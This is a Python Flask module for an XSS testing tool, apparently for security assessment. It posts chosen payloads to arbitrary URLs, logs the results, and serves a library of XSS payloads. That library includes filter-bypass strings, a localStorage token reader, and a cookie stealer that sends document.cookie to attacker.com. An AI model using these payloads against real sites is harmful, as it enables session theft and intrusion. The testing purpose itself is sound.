import sys
import os
sys.path.insert(0, os.path.dirname(os.path.dirname(__file__)))

from flask import Blueprint, request, jsonify
from datetime import datetime
from services.xss_service import test_xss
from models.database import get_connection, log_audit

xss_bp = Blueprint('xss', __name__)

# Built-in payload library
PAYLOAD_LIBRARY = [
    {"name": "Basic Alert", "payload": "<script>alert('XSS')</script>", "category": "Basic"},
    {"name": "Image OnError", "payload": "<img src=x onerror=alert('XSS')>", "category": "Event Handler"},
    {"name": "SVG OnLoad", "payload": "<svg onload=alert('XSS')>", "category": "HTML5"},
    {"name": "Cookie Stealer", "payload": "<script>document.location='http://attacker.com/steal?c='+document.cookie</script>", "category": "Advanced"},
    {"name": "LocalStorage Read", "payload": "<script>alert(localStorage.getItem('token'))</script>", "category": "Advanced"},
    {"name": "Iframe Inject", "payload": "<iframe src=javascript:alert('XSS')>", "category": "Legacy"},
    {"name": "DOM XSS", "payload": "';alert('XSS')//", "category": "DOM-based"},
    {"name": "Angular Template", "payload": "{{constructor.constructor('alert(1)')()}}", "category": "Framework"},
    {"name": "Data URI", "payload": "<a href=data:text/html,<script>alert('XSS')</script>>Click</a>", "category": "Data URI"},
    {"name": "CSS Expression", "payload": "<div style=width:expression(alert('XSS'))>", "category": "CSS"},
    {"name": "Unicode Bypass", "payload": "<\u0073cript>alert('XSS')<\/script>", "category": "Bypass"},
    {"name": "Double Encoding", "payload": "%253Cscript%253Ealert('XSS')%253C%252Fscript%253E", "category": "Bypass"},
]


@xss_bp.route('/api/xss-test', methods=['POST'])
def xss_test():
    data = request.get_json()
    url = data.get('url', '').strip()
    payload = data.get('payload', '').strip()
    waf_level = data.get('waf_level', 'none')

    if not url or not payload:
        return jsonify({"error": "URL and payload are required"}), 400

    result = test_xss(url, payload, waf_level)
    result['timestamp'] = datetime.now().isoformat()

    # Save to DB
    conn = get_connection()
    conn.execute(
        "INSERT INTO xss_tests (target_url, payload, vulnerable, severity, response_snippet) VALUES (?, ?, ?, ?, ?)",
        (url, payload, 1 if result['vulnerable'] else 0,
         result['severity'], result['response_snippet'][:500])
    )
    conn.commit()
    conn.close()

    # Audit
    status = "VULNERABLE" if result['vulnerable'] else "SAFE"
    log_audit(
        f"XSS test {status} on {url}",
        "XSS_TEST",
        f"Payload: {payload[:60]}... | Severity: {result['severity']}",
        "CRITICAL" if result['vulnerable'] and result['severity'] in ['Critical', 'High'] else "INFO"
    )

    return jsonify(result)


@xss_bp.route('/api/xss/payloads', methods=['GET'])
def get_payloads():
    category = request.args.get('category')
    if category:
        filtered = [p for p in PAYLOAD_LIBRARY if p['category'] == category]
        return jsonify(filtered)
    return jsonify(PAYLOAD_LIBRARY)


@xss_bp.route('/api/xss/history', methods=['GET'])
def xss_history():
    conn = get_connection()
    tests = conn.execute(
        "SELECT * FROM xss_tests ORDER BY created_at DESC LIMIT 30"
    ).fetchall()
    conn.close()
    return jsonify([dict(t) for t in tests])
